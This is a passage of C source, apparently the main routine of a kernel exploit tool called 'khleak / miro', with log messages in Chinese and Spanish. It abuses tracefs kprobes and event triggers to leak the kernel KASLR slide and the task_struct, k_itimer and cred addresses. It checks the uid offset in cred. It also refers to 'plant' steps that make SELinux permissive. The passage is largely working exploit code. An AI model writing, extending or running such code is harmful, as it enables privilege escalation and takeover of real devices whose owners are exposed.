			for (int k = 2; k < argc; k++)
				if (!strcmp(argv[k], "--safe"))
					safe = 1;
			race_set_no_arm(safe);
		}

		if (leak_slide(&s)) {
			ERR("slide 泄漏失败");
			return 1;
		}
		return plant_delcount(s, attempts, !race_no_arm());
	}









	if (strcmp(cmd, "slide") && strcmp(cmd, "task") &&
	    strcmp(cmd, "ktimer") && strcmp(cmd, "all") &&
	    strcmp(cmd, "credtest")) {
		ERR("未知命令: %s", cmd);
		usage(argv[0]);
		return 2;
	}
	/* 前置检查：这两个文件必须可写，否则后面全是无效工作 */
	LOG("=== khleak / miro ===");
	LOG("kernel : %s", MIRO_KERNEL_RELEASE);
	LOG("uid=%u", (unsigned)getuid());
	{
		char ctx[128] = "(unreadable)";
		FILE *f = fopen("/proc/self/attr/current", "r");

		if (f) {
			if (fgets(ctx, sizeof(ctx), f)) {
				ctx[strcspn(ctx, "\r\n")] = '\0';
			}
			fclose(f);
		}
		LOG("ctx    : %s", ctx);
	}
	LOG("tracefs: kprobe=%s trigger=%s",
	    (access(MIRO_KPROBE_EVENTS, W_OK) == 0) ? "W" : "-",
	    (access(MIRO_EV_TRIGGER, W_OK) == 0) ? "W" : "-");
	iomem_dump_ram();

	if (access(MIRO_KPROBE_EVENTS, W_OK) != 0) {
		if (g_lagos) {
			LOG("[lagos] kprobe_events no escribible (SELinux): "
			    "sin kprobes de momento");
			LOG("[lagos] disponibles: slide, plant --target selinux, "
			    "cred (por records kmem)");
			LOG("[lagos] task_struct exige permissive primero: "
			    "plant --target selinux");
		} else {
			ERR("%s 不可写，无法继续", MIRO_KPROBE_EVENTS);
			return 1;
		}
	}
	if (access(MIRO_EV_TRIGGER, W_OK) != 0) {
		ERR("%s 不可写，事件无法 arm", MIRO_EV_TRIGGER);
		return 1;
	}

	if (leak_slide(&g_slide)) {
		ERR("slide 泄漏失败");
		trace_cleanup_all();
		return 1;
	}

	if (!strcmp(cmd, "slide")) {
		trace_cleanup_all();
		return 0;
	}

	if (!strcmp(cmd, "credtest")) {
		uint64_t cred = 0;
		int rc2;

		if (g_lagos)
			rc2 = lagos_cred(g_slide, &cred);
		else
			rc2 = -ENOSYS;
		trace_cleanup_all();
		if (rc2) {
			ERR("credtest falló rc=%d", rc2);
			return 1;
		}
		LOG("[credtest] cred = 0x%" PRIx64
		    "  (uid estaría @+0x%x)", cred, MIRO_CRED_UID);
		return 0;
	}

	{
		uint64_t task = 0;
		uint64_t kva = 0;
		int want = DEF_VICTIM;

		if (argc > 2)
			want = atoi(argv[2]);

		if (!strcmp(cmd, "task") || !strcmp(cmd, "all")) {
			if (leak_task(g_slide, &task)) {
				ERR("task 泄漏失败");
				rc = 1;
			} else if (check_pfn(task, "task_struct")) {
				ERR("task_struct 地址不合理，"
				    "MIRO_LINEAR_BASE 可能错");
				rc = 1;
			}
		}

		if (!strcmp(cmd, "ktimer") || !strcmp(cmd, "all")) {
			if (leak_kitimer(g_slide, want, DEF_TIMERS, &kva)) {
				ERR("k_itimer 泄漏失败");
				rc = 1;
			} else if (check_pfn(kva, "k_itimer")) {
				ERR("k_itimer 地址不合理，"
				    "MIRO_LINEAR_BASE 可能错");
				rc = 1;
			} else {
				LOG("[ok] linear_base=0x%" PRIx64
				    " 通过 pfn 校验",
				    (uint64_t)MIRO_LINEAR_BASE);
			}
		}
	}

	trace_cleanup_all();

	LOG("");
	if (rc == 0)
		LOG("=== 全部通过：泄漏层在 miro 上可用 ===");
	else
		LOG("=== 有失败项，见上面的 ERR ===");
	return rc;
}
